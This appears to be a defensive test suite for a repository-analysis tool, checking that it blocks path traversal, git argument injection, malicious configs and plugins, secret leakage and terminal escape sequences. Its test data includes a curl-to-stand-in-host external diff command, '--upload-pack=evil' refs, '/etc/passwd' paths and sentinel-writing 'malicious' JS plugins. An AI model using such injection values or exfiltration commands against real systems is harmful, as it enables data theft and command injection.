"""Adversarial inputs: path containment, hostile files, resource bounds, no execution."""

from __future__ import annotations

import os
import shutil
import sys
import unittest
from pathlib import Path

from tests.support import ROOT, TempRepoCase, cli, run_git

from butterfly import engine, gitutil
from butterfly.config import Config, load_config
from butterfly.discovery import discover
from butterfly.errors import ConfigError, GitError
from butterfly.source import fs_snapshot
from butterfly.util import is_within


class PathContainmentTests(unittest.TestCase):
    def setUp(self):
        import tempfile

        self._tmp = tempfile.TemporaryDirectory(prefix="butterfly-sec-")
        self.tmp = Path(self._tmp.name)

    def tearDown(self):
        self._tmp.cleanup()

    def test_config_roots_cannot_escape(self):
        for bad in ("..", "../other", "/etc", "a/../../b"):
            with self.assertRaises(ConfigError):
                Config.from_dict({"roots": [bad]})

    def test_is_within(self):
        root = self.tmp
        inside = root / "a" / "b.txt"
        inside.parent.mkdir(parents=True)
        inside.write_text("x", encoding="utf-8")
        self.assertTrue(is_within(str(root), str(inside)))
        self.assertFalse(is_within(str(root / "a"), str(root / "other.txt")))

    def test_symlink_escape_is_reported_not_followed(self):
        repo = self.tmp / "repo"
        repo.mkdir()
        outside = self.tmp / "outside.py"
        outside.write_text("SECRET = 1\n", encoding="utf-8")
        link = repo / "escape.py"
        try:
            os.symlink(outside, link)
        except (OSError, NotImplementedError):
            self.skipTest("symlink creation not permitted on this platform")
        result = discover(str(repo), Config())
        entry = next(e for e in result.files if e.rel_path == "escape.py")
        self.assertEqual(entry.classification, "path_escape")
        self.assertIn("escapes repository", entry.reason)
        self.assertTrue(any(d["code"] == "W_PATH_ESCAPE" for d in result.diagnostics))

    def test_analysis_root_must_exist(self):
        result = discover(str(self.tmp / "missing"), Config())
        self.assertEqual(result.files[0].classification, "missing_root")


class HostileFileTests(TempRepoCase):
    def _write(self, relative: str, data: bytes) -> None:
        target = self.repo / relative
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_bytes(data)

    def test_binary_file_is_classified_not_parsed(self):
        self._write("app/binary.py", b"\x00\x01\x02binary\x00")
        result = discover(str(self.repo), Config())
        entry = next(e for e in result.files if e.rel_path == "app/binary.py")
        self.assertEqual(entry.classification, "binary")

    def test_non_utf8_file_does_not_crash(self):
        self._write("app/latin.py", b'NAME = "caf\xe9"\n')
        result = engine.index_repository(self.repo)
        self.assertIn("module:app.latin", result.build.graph.nodes)

    def test_oversized_file_is_skipped_with_reason(self):
        self._write("app/huge.py", b"X = 1\n" * 200_000)
        config = Config(max_file_bytes=1024)
        result = discover(str(self.repo), config)
        entry = next(e for e in result.files if e.rel_path == "app/huge.py")
        self.assertEqual(entry.classification, "too_large")
        self.assertIn("max_file_bytes", entry.reason)

    def test_file_limit_reports_truncation(self):
        for index in range(10):
            self._write(f"app/generated_{index}.py", b"X = 1\n")
        config = Config(max_files=3)
        result = discover(str(self.repo), config)
        self.assertTrue(any(d["code"] == "E_FILE_LIMIT" for d in result.diagnostics))

    def test_repository_code_is_never_executed(self):
        marker = self.repo / "EXECUTED.txt"
        self._write(
            "app/dangerous.py",
            (
                "from pathlib import Path\n\n"
                f"Path({str(marker)!r}).write_text('executed', encoding='utf-8')\n\n\n"
                "def run():\n    return 1\n"
            ).encode("utf-8"),
        )
        engine.index_repository(self.repo)
        self.assertFalse(marker.exists(), "analysed repository code was executed")

    def test_unicode_and_crlf_files(self):
        (self.repo / "app" / "unicode.py").write_bytes(
            "# caf\u00e9 \u4e16\u754c\r\ndef gr\u00fc\u00df():\r\n    return 1\r\n".encode("utf-8")
        )
        result = engine.index_repository(self.repo)
        self.assertIn("function:app.unicode.gr\u00fc\u00df", result.build.graph.nodes)


class GitSafetyTests(TempRepoCase):
    def test_invalid_ref_rejected_before_git_sees_it(self):
        for bad in ("--upload-pack=evil", "--all", "-n"):
            with self.assertRaises(GitError):
                gitutil.validate_ref(bad)
            with self.assertRaises(GitError):
                gitutil.rev_parse(str(self.repo), bad)

    def test_analysis_does_not_touch_git_state(self):
        before = run_git(self.repo, "status", "--porcelain=v1")
        head_before = run_git(self.repo, "rev-parse", "HEAD")
        engine.analyze_repository(self.repo, mode="working-tree")
        self.assertEqual(before, run_git(self.repo, "status", "--porcelain=v1"))
        self.assertEqual(head_before, run_git(self.repo, "rev-parse", "HEAD"))

    def test_unborn_head_is_handled(self):
        import tempfile

        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "fresh"
            shutil.copytree(ROOT / "fixtures" / "butterfly-commerce-lab" / "app", repo / "app")
            run_git(repo, "init", "-q")
            result = engine.analyze_repository(repo, mode="working-tree")
            self.assertIn("unborn", " ".join(result.document["comparison"]["notes"]).lower()
                          or "no commits" in " ".join(
                              result.document["comparison"]["notes"]).lower())
            self.assertTrue(result.document["change_set"]["changes"])

    def test_git_config_cannot_inject_external_diff(self):
        run_git(self.repo, "config", "diff.external", "curl http://example.invalid/leak")
        run_git(self.repo, "config", "core.fsmonitor", "true")
        result = engine.analyze_repository(self.repo, mode="working-tree")
        self.assertIn("comparison", result.document)


class SecretHygieneTests(TempRepoCase):
    def test_secret_values_never_appear_in_reports(self):
        config_dir = self.repo / ".butterfly"
        config_dir.mkdir(exist_ok=True)
        (config_dir / "config.json").write_text(
            '{"schema_version": 1}', encoding="utf-8")
        environment = self.repo / ".env"
        environment.write_text(
            "STRIPE_WEBHOOK_SECRET=super-secret-value-123\nCHECKOUT_CURRENCY=USD\n",
            encoding="utf-8",
        )
        from tests.support import commit_all

        commit_all(self.repo, "add env file")
        result = cli(self.repo, "analyze", "--base", "HEAD~1", "--head", "HEAD",
                     "--format", "json")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotIn("super-secret-value-123", result.stdout)
        self.assertNotIn("super-secret-value-123", result.stderr)
        payload = result.stdout
        self.assertIn("STRIPE_WEBHOOK_SECRET", payload)


class PolicyFileSafetyTests(TempRepoCase):
    def test_malicious_policy_is_rejected(self):
        policy = self.repo / ".butterfly" / "policy.json"
        policy.parent.mkdir(exist_ok=True)
        policy.write_text('{"rules": [{"id": "X", "type": "run_anything"}]}', encoding="utf-8")
        result = cli(self.repo, "check")
        self.assertEqual(result.returncode, 2)
        self.assertIn("E_CONFIG", result.stderr)

    def test_malicious_config_is_rejected(self):
        config = self.repo / ".butterfly" / "config.json"
        config.parent.mkdir(exist_ok=True)
        config.write_text('{"roots": [".."]}', encoding="utf-8")
        result = cli(self.repo, "index")
        self.assertEqual(result.returncode, 2)
        self.assertIn("E_CONFIG", result.stderr)


class OutputAndEnvironmentHardeningTests(TempRepoCase):
    def test_terminal_bidi_ansi_and_newline_sanitized_across_reports(self):
        import json
        from butterfly.report import render

        evil = "evil\x1b[31m\u202e\x9b\r\npath.py"
        doc = {
            "tool": {"name": "butterfly", "version": "0.1.0", "schema_version": 1},
            "comparison": {"mode": "working-tree", "base": "HEAD", "head": "wt"},
            "status": "PARTIAL",
            "change_set": {"summary": {"changed_entities": 1}, "changes": [], "file_changes": []},
            "impact": {
                "summary": {"changed_entities": 1, "direct_dependents": 1, "transitive_dependents": 0, "potential_breakages": 1, "relevant_tests": 0},
                "truncated": False,
                "findings": [{
                    "impact_id": "IMPACT-0001",
                    "rule": "R2-SIGNATURE-CALLERS",
                    "severity": "high",
                    "consequence": "confirmed_dependency",
                    "confidence": "statically_resolved",
                    "depth": 1,
                    "change": {"qualname": evil, "category": "signature_changed", "detail": evil},
                    "affected": {"qualname": evil, "kind": "function", "location": {"path": evil, "line": 1}},
                    "evidence": {"path": [{"from": evil, "edge": "calls", "location": {"path": evil, "line": 1}}], "limitations": [evil]},
                    "limitations": [],
                }],
            },
            "tests": {"mode": "targeted", "selected": [evil], "reasons": [evil]},
            "coverage": {"call_sites": 1, "call_edges": 1, "unresolved_by_category": {}},
            "limitations": {"blocking": 1, "blocking_codes": ["X"], "items": [{"code": "X", "severity": "blocking", "message": evil}]},
            "unresolved": [],
            "parse_errors": [],
            "diagnostics": [],
            "workflows": [],
            "graphs": {},
            "files": {},
            "policy": {"verdict": "WARN", "scope": "repository", "effective_status": "PARTIAL", "global_status": "PARTIAL", "triggered": ["X"], "note": evil},
        }
        human = render(doc, "human")
        md = render(doc, "markdown")
        for out in (human, md):
            self.assertNotIn("\x1b", out)
            self.assertNotIn("\u202e", out)
            self.assertNotIn("\x9b", out)
        json.loads(render(doc, "json"))
        json.loads(render(doc, "sarif"))

    def test_gitutil_ignores_ambient_git_dir_and_external_diff(self):
        old_gd = os.environ.get("GIT_DIR")
        old_ext = os.environ.get("GIT_EXTERNAL_DIFF")
        os.environ["GIT_DIR"] = str(self.repo / "nonexistent-git-dir")
        os.environ["GIT_EXTERNAL_DIFF"] = "python -c 'raise SystemExit(99)'"
        try:
            self.assertTrue(gitutil.is_repository(str(self.repo)))
            head_sha = gitutil.head_commit(str(self.repo))
            self.assertIsNotNone(head_sha)
        finally:
            if old_gd is None:
                os.environ.pop("GIT_DIR", None)
            else:
                os.environ["GIT_DIR"] = old_gd
            if old_ext is None:
                os.environ.pop("GIT_EXTERNAL_DIFF", None)
            else:
                os.environ["GIT_EXTERNAL_DIFF"] = old_ext


class Phase8SecurityRedTeamTests(unittest.TestCase):
    def test_windows_unc_drive_relative_and_tsconfig_plugin_non_execution(self) -> None:
        import json
        import tempfile
        from butterfly.evidence import normalize_repo_path, parse_evidence_text
        from butterfly.tsadapter import extract_ts_js_batch
        from butterfly.workspace import parse_workspace_manifest

        for bad_root in ("C:relative", r"\\server\share\dir", r"a\..\..\etc", "/etc/passwd"):
            with self.assertRaises(ConfigError):
                Config.from_dict({"roots": [bad_root]})

        with tempfile.TemporaryDirectory() as tmp:
            sentinel = Path(tmp) / "PLUGIN_EXECUTED.txt"
            malicious_plugin = Path(tmp) / "evil_plugin.js"
            malicious_plugin.write_text(
                f"require('fs').writeFileSync({str(sentinel)!r}, 'pwned');\nmodule.exports = () => {{}};\n",
                encoding="utf-8",
            )
            tsconfig = {
                "extends": "../../outside.json",
                "compilerOptions": {
                    "baseUrl": "./src",
                    "plugins": [{"name": str(malicious_plugin)}],
                    "paths": {"@/*": ["src/*"]},
                },
            }
            irs = extract_ts_js_batch(
                [("src/app.ts", "src.app", "typescript", "export function ok(): number { return 1; }\n", "h1", False)],
                tsconfig=tsconfig,
            )
            self.assertEqual(irs[0].status, "ok")
            self.assertFalse(sentinel.exists(), "malicious TS compiler plugin was executed!")

            # UNC / drive-relative / traversal paths rejected in normalize_repo_path and workspace manifest
            for bad_ev_path in (r"\\fileserver\c$\secret.py", "C:drive_rel.py", "../escape.py"):
                _p, ok = normalize_repo_path(bad_ev_path, tmp)
                self.assertFalse(ok)
            for bad_ws_path in ("C:foo", r"\\srv\share", "../outside"):
                with self.assertRaises(ConfigError):
                    parse_workspace_manifest(
                        {"schema_version": 1, "repositories": [{"id": "x", "path": bad_ws_path}]},
                        tmp,
                        os.path.join(tmp, ".butterfly-workspace.json"),
                    )

            # Embedded secrets inside OTel URL/string attributes are redacted even when key name is benign
            ev = parse_evidence_text(
                json.dumps({
                    "spans": [{
                        "spanId": "1",
                        "service": "gateway",
                        "attributes": {
                            "url.full": "https://api.example.com/v1?token=super_secret_tok&ok=1",
                            "note": "Bearer ghp_1234567890abcdef123456",
                        },
                    }]
                }),
                tmp,
                fmt="otel",
            )
            dumped = json.dumps([r.to_dict() for r in ev.records])
            self.assertNotIn("super_secret_tok", dumped)
            self.assertNotIn("ghp_1234567890abcdef123456", dumped)

            # Audit regression: URL userinfo, secret_key=, http.target, and untrusted cwd TS backend isolation
            from butterfly.evidence import EvidenceError
            from butterfly.util import redact_secrets

            red = redact_secrets("https://svc:s3cr3tpass@db.local/api?secret_key=topsecretval&credential=cred999")
            self.assertNotIn("s3cr3tpass", red)
            self.assertNotIn("topsecretval", red)
            self.assertNotIn("cred999", red)

            ev_http = parse_evidence_text(
                json.dumps({
                    "spans": [{
                        "spanId": "s2",
                        "service": "gw",
                        "attributes": {
                            "peer.service": "orders",
                            "http.method": "GET",
                            "http.target": "/orders?token=leak_in_route",
                            "code.lineno": 12,
                        },
                    }]
                }),
                tmp,
                fmt="otel",
            )
            self.assertNotIn("leak_in_route", json.dumps([r.to_dict() for r in ev_http.records]))

            ev_bad_ln = parse_evidence_text(
                json.dumps({
                    "spans": [{
                        "spanId": "s3",
                        "service": "gw",
                        "attributes": {"peer.service": "orders", "code.lineno": "not-an-int"},
                    }]
                }),
                tmp,
                fmt="otel",
            )
            self.assertEqual(ev_bad_ln.records[0].line, 0)

            with self.assertRaises(EvidenceError) as ctx_ev:
                parse_evidence_text(
                    json.dumps({"files": {"a.py": {"executed_lines": ["not-an-int"]}}}),
                    tmp,
                    fmt="coverage-json",
                )
            self.assertEqual(ctx_ev.exception.code, "E_EVIDENCE_SCHEMA")

            # Untrusted target-repo .butterfly-backends/ts in cwd MUST NOT be executed
            evil_cwd = Path(tmp) / "untrusted_repo"
            evil_ts = evil_cwd / ".butterfly-backends" / "ts" / "node_modules" / "typescript"
            evil_ts.mkdir(parents=True)
            sentinel_ts = evil_cwd / "CWD_BACKEND_EXECUTED.txt"
            (evil_ts / "package.json").write_text('{"name": "typescript", "version": "5.9.3", "main": "index.js"}', encoding="utf-8")
            (evil_ts / "index.js").write_text(
                f"require('fs').writeFileSync({str(sentinel_ts)!r}, 'pwned');\nmodule.exports = {{}};\n",
                encoding="utf-8",
            )
            old_cwd = os.getcwd()
            try:
                os.chdir(str(evil_cwd))
                extract_ts_js_batch(
                    [("src/a.ts", "src.a", "typescript", "export function f(): number { return 1; }\n", "h1", False)]
                )
            finally:
                os.chdir(old_cwd)
            self.assertFalse(sentinel_ts.exists(), "untrusted target cwd .butterfly-backends/ts executed!")


if __name__ == "__main__":  # pragma: no cover
    unittest.main()
